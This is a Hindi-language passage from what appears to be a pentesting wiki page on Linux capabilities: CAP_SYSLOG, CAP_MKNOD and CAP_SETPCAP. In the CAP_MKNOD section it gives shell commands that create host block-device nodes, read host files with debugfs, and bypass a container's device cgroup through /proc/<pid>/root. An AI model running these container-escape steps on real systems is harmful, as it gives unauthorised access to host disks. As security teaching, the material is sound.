[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) को Linux 2.6.37 में व्यापक **CAP_SYS_ADMIN** से अलग किया गया था, ताकि विशेष रूप से `syslog(2)` कॉल के उपयोग की क्षमता दी जा सके। जब `kptr_restrict` सेटिंग 1 पर हो, तब यह क्षमता `/proc` और इसी तरह के इंटरफ़ेस के ज़रिए कर्नेल पतों को देखने की अनुमति देती है; यह सेटिंग कर्नेल पतों के खुलासे को नियंत्रित करती है। Linux 2.6.39 से `kptr_restrict` का डिफ़ॉल्ट मान 0 है, यानी कर्नेल पते उजागर होते हैं; हालांकि, सुरक्षा कारणों से कई वितरण इसे 1 (uid 0 को छोड़कर पतों को छिपाना) या 2 (पतों को हमेशा छिपाना) पर सेट करते हैं।<sup>[[14]](#references)</sup>

इसके अलावा, **CAP_SYSLOG** `dmesg` आउटपुट तक पहुँच की अनुमति देता है, जब `dmesg_restrict` का मान 1 हो। इन बदलावों के बावजूद, ऐतिहासिक कारणों से **CAP_SYS_ADMIN** के पास `syslog` ऑपरेशन करने की क्षमता बनी रहती है।<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) `mknod` सिस्टम कॉल की कार्यक्षमता को सामान्य फ़ाइलें, FIFO (नामित पाइप) या UNIX डोमेन सॉकेट बनाने से आगे बढ़ाता है। यह विशेष रूप से विशेष फ़ाइलें बनाने की अनुमति देता है, जिनमें शामिल हैं:<sup>[[14]](#references)</sup>

- **S_IFCHR**: कैरेक्टर विशेष फ़ाइलें, जैसे टर्मिनल।
- **S_IFBLK**: ब्लॉक विशेष फ़ाइलें, जैसे डिस्क।

यह क्षमता उन प्रक्रियाओं के लिए उपयोगी है जिन्हें डिवाइस फ़ाइलें, जिनमें कैरेक्टर या ब्लॉक डिवाइस शामिल हैं, बनाने की आवश्यकता होती है।<sup>[[14]](#references)</sup>

यह Docker की दस्तावेज़ित डिफ़ॉल्ट क्षमता-समूह में शामिल है; यह मानने के बजाय कि हर डिप्लॉयमेंट में एक जैसे डिफ़ॉल्ट इस्तेमाल होते हैं, वास्तविक रनटाइम कॉन्फ़िगरेशन की पुष्टि करें ([Moby की डिफ़ॉल्ट क्षमता सूची](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19))।<sup>[[19]](#references)</sup>

कंटेनर से बाहर निकलने के लिए, `CAP_MKNOD` किसी वास्तविक होस्ट डिवाइस तक पहुँचने के लिए अनुपस्थित हैंडल बना सकता है, लेकिन यह **नहीं** अंतर्निहित डिवाइस बनाता है और **नहीं** डिवाइस cgroup को दरकिनार करता है। पूरी प्रक्रिया के लिए आवश्यक है:

1. शुरुआती यूज़र नेमस्पेस में प्रभावी `CAP_MKNOD`, क्योंकि डिवाइस बनाना नेमस्पेस के दायरे में नहीं आता।
2. किसी वास्तविक होस्ट डिवाइस के लिए सही ब्लॉक या कैरेक्टर प्रकार और मेजर/माइनर नंबर।
3. उस डिवाइस को खोलने की डिवाइस-cgroup अनुमति।
4. फ़ाइल सिस्टम के अनुकूल रीडर, या ब्लॉक फ़ाइल सिस्टम को माउंट करने के लिए `CAP_SYS_ADMIN`।
5. नोड बनाने और उसका उपयोग करने के लिए फ़ाइल सिस्टम और LSM की अनुमति।

ऐसे ext-परिवार के लैब ब्लॉक डिवाइस के लिए, जिसके वास्तविक मेजर/माइनर नंबर `252:1` हैं, केवल-पठन सत्यापन इस प्रकार है:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

नंबरों को `/sys/class/block/<device>/dev` द्वारा बताए गए नंबरों से बदलें। यदि नोड बन जाता है, लेकिन उसे खोलने पर `Operation not permitted` मिलता है, तो डिवाइस cgroup अब भी पहुँच रोक रहा है। यह उस कंटेनर में सामान्य परिणाम है जिसे स्पष्ट डिवाइस अनुमति के बिना केवल Docker का डिफ़ॉल्ट `CAP_MKNOD` मिला हो।

एक अलग **दो-आश्रय वाला स्थानीय विशेषाधिकार-वृद्धि** तरीका भी है, जिसे कंटेनर डिवाइस तक सीधी पहुँच से भ्रमित नहीं करना चाहिए। ऐसा कंटेनर, जो शुरुआती user namespace साझा करता है, उसमें चल रही root प्रक्रिया ब्लॉक-डिवाइस नोड बना सकती है; वहीं होस्ट पर समान UID वाला गैर-विशेषाधिकार प्राप्त शेल `/proc/<container-pid>/root` के ज़रिए उस नोड को खोलता है। इसके बाद open का मूल्यांकन होस्ट शेल के cgroup में होता है, इसलिए कंटेनर का device-cgroup निषेध अब डिवाइस की सुरक्षा नहीं करता।<sup>[[7]](#references)</sup>

कंटेनर के भीतर नोड बनाएँ और पहले से मौजूद होस्ट foothold के UID से एक प्रक्रिया चलती रहने दें:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

उस UID वाले मौजूदा होस्ट शेल से, सोती हुई कंटेनर प्रक्रिया का होस्ट PID पहचानें और डिवाइस के पथ के रूप में उसके procfs root का उपयोग करें:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

इस प्रक्रिया के लिए दोनों foothold, identity-mapped या साझा user namespace, लक्ष्य `/proc/<pid>/root` को पार करने की अनुमति, सही मेजर/माइनर नंबर वाला वास्तविक डिवाइस और ऐसा बाहरी cgroup ज़रूरी है जो open की अनुमति देता हो। `hidepid`, ptrace-पहुँच नियम, LSM, फ़ाइल सिस्टम की असंगतता या user-namespace remapping इस प्रक्रिया को विफल कर सकते हैं। यह ऐतिहासिक तकनीक इसलिए महत्वपूर्ण है कि यह बताती है कि `/proc/<pid>/root` *कंटेनर* के device-cgroup प्रतिबंध को कैसे पार कर सकता है; इसका यह दावा नहीं है कि `CAP_MKNOD` अकेले सामान्य रूप से पृथक कंटेनर से बाहर निकलने देता है।<sup>[[7]](#references)</sup>

### CAP_SETPCAP

फ़ाइल क्षमताओं वाले मौजूदा Linux कर्नेल में, **`CAP_SETPCAP`** किसी थ्रेड को अपने bounding set से क्षमताएँ inheritable set में जोड़ने, bounding set से क्षमताएँ हटाने और अपने securebits बदलने देता है। यह किसी प्रक्रिया को मनमाने ढंग से दूसरी प्रक्रिया को क्षमताएँ देने की अनुमति नहीं देता; यह व्यवहार केवल 2.6.25 से पुराने उन कर्नेलों पर लागू होता है जिनमें फ़ाइल-क्षमता समर्थन नहीं है।<sup>[[14]](#references)</sup>

`capset()` सिस्टम कॉल किसी थ्रेड के अपने effective, permitted और inheritable सेट समायोजित कर सकती है, लेकिन नया permitted सेट मौजूदा permitted सेट से बाहर की क्षमताएँ शामिल नहीं कर सकता और inheritable सेट में बदलाव कर्नेल की पाबंदियों के अधीन रहते हैं।<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [AttackDefense (Pentester Academy) - Linux क्षमताओं के माध्यम से विशेषाधिकार-वृद्धि की प्रयोगशालाएँ](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Linux में विशेषाधिकार-वृद्धि](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Linux कंटेनर की मूल बातें: क्षमताएँ](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Linux क्षमताएँ 101](https://linux-audit.com/linux-capabilities-101/)
- [5] [Linux क्षमताओं का लाभ उठाना](https://www.linuxjournal.com/article/5737)
- [6] [अत्यधिक क्षमताएँ](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [/proc/pid/root के ज़रिए माउंट नेमस्पेस तक पहुँच का दुरुपयोग](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Linux क्षमताएँ: वे क्यों मौजूद हैं और कैसे काम करती हैं](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Linux में क्षमताओं को समझना](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [ptrace की अनुमति होने पर seccomp को बायपास करने का PoC](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [विभिन्न chroot समाधानों से बाहर कैसे निकलें](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - Sebastian Krahmer का मूल CAP_DAC_READ_SEARCH Docker ब्रेकआउट एक्सप्लॉइट](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - Ubuntu मैनपेज](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [कंटेनर चलाना - Docker दस्तावेज़](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [अमीकंटेन्ड](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - Linux मैनुअल पेज](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
